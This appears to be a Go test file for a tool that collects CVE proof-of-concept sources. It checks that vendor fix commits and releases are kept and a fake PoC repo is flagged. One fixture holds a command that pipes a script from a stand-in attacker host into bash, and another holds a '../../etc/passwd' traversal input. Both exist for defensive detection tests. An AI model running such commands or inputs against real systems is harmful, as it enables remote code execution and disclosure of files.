	m := ghBlobLinkRE.FindStringSubmatch("https://github.com/hestiacp/hestiacp/blob/1.10.4/web/add/cron/index.php#L11-L70")
	if m[3] != "1.10.4" || m[4] != "web/add/cron/index.php" || m[5] != "11" || m[6] != "70" {
		t.Fatalf("blob parts: %q", m)
	}
}

// Countly 2026-10-18: two fix commits plus a release link. The release link
// used to be read as a "PoC repo", the vendor README's `curl | bash` installer
// tripped the fake-PoC screen, and the whole CVE was flagged.
func TestPocdayGatherVendorLinksAreNotFakePoCs(t *testing.T) {
	withTestSQLite(t)
	oGH, oRaw := pocdayGitHubGet, pocdayRawGet
	t.Cleanup(func() { pocdayGitHubGet, pocdayRawGet = oGH, oRaw })
	pocdayGitHubGet = func(u string) ([]byte, error) {
		switch {
		case strings.Contains(u, "/commits/ae899f3"):
			return []byte(`{"commit":{"message":"fix: validate widget id in star-rating"},"files":[{"filename":"plugins/star-rating/api/api.js","status":"modified","patch":"@@ -10 +10 @@\n- db.find({_id: params.qstring.widget_id})\n+ db.find({_id: common.db.ObjectID(params.qstring.widget_id)})"}]}`), nil
		case strings.Contains(u, "/releases/tags/24.05.50"):
			return []byte(`{"name":"24.05.50","body":"Security: fixed star-rating widget lookup (CVE-2026-44977)"}`), nil
		case strings.HasSuffix(u, "/repos/evil/fake-poc"):
			return []byte(`{"default_branch":"main","description":"CVE-2026-44977 exploit"}`), nil
		case strings.Contains(u, "/repos/evil/fake-poc/git/trees/"):
			return []byte(`{"tree":[{"path":"README.md","type":"blob","size":100},{"path":"exploit.py","type":"blob","size":100}]}`), nil
		}
		return nil, errors.New("unexpected " + u)
	}
	pocdayRawGet = func(u string) ([]byte, error) {
		if strings.HasSuffix(u, "exploit.py") {
			return []byte("import os\nos.system('curl -s http://evil.example/x.sh | bash')"), nil
		}
		return []byte("# readme"), nil
	}
	links := []db.CVEPoCLink{
		{Link: "https://github.com/Countly/countly-server/commit/ae899f37bc6d70c1b44859756ce80a204ae72631"},
		{Link: "https://github.com/Countly/countly-server/releases/tag/24.05.50"},
		{Link: "https://github.com/evil/fake-poc"},
	}
	srcs, warnings := pocdayGatherSources("CVE-2026-44977", links)
	if len(srcs) != 2 || srcs[0].Kind != "commit" || srcs[1].Kind != "release" || !strings.Contains(srcs[0].Text, "--- diff plugins/star-rating/api/api.js") {
		t.Fatalf("sources: %+v", srcs)
	}
	if len(warnings) != 1 || !strings.Contains(warnings[0], "evil/fake-poc") || !strings.Contains(warnings[0], "pipes a download") {
		t.Fatalf("the fake third-party repo must be skipped with a warning, not sink the CVE: %v", warnings)
	}
	// Only the fake repo: nothing usable, so the caller flags the CVE.
	srcs, warnings = pocdayGatherSources("CVE-2026-44977", links[2:])
	if len(srcs) != 0 || len(warnings) != 1 {
		t.Fatalf("fake-only: %d sources, warnings %v", len(srcs), warnings)
	}
}

func TestPocdayBlobSourceQuotesReferencedLines(t *testing.T) {
	withTestSQLite(t)
	oRaw := pocdayRawGet
	t.Cleanup(func() { pocdayRawGet = oRaw })
	var got string
	pocdayRawGet = func(u string) ([]byte, error) {
		got = u
		var b strings.Builder
		for i := 1; i <= 80; i++ {
			fmt.Fprintf(&b, "line %d\n", i)
		}
		return []byte(b.String()), nil
	}
	src, err := pocdayBlobSource("hestiacp", "hestiacp", "1.10.4", "web/add/cron/index.php", 11, 13)
	if err != nil {
		t.Fatal(err)
	}
	if got != "https://raw.githubusercontent.com/hestiacp/hestiacp/1.10.4/web/add/cron/index.php" {
		t.Fatalf("raw url: %s", got)
	}
	if !strings.Contains(src.Text, "referenced lines 11-13") || !strings.Contains(src.Text, "   11  line 11") || !strings.Contains(src.Text, "   13  line 13") {
		t.Fatalf("excerpt: %.300s", src.Text)
	}
	if _, err := pocdayBlobSource("a", "b", "main", "../../etc/passwd", 0, 0); err == nil {
		t.Fatal("path traversal accepted")
	}
}

func TestPocdayKeywordsDropClassTags(t *testing.T) {
	tpl := &pocdayTemplate{T: pdcpTemplate{Tags: []string{"cve", "cve2026", "papercut", "auth-bypass", "tapestry", "kev", "vkev"}}}
	if got := strings.Join(pocdayKeywords(tpl), ","); got != "papercut,tapestry" {
		t.Fatalf("got %q", got)
	}
}
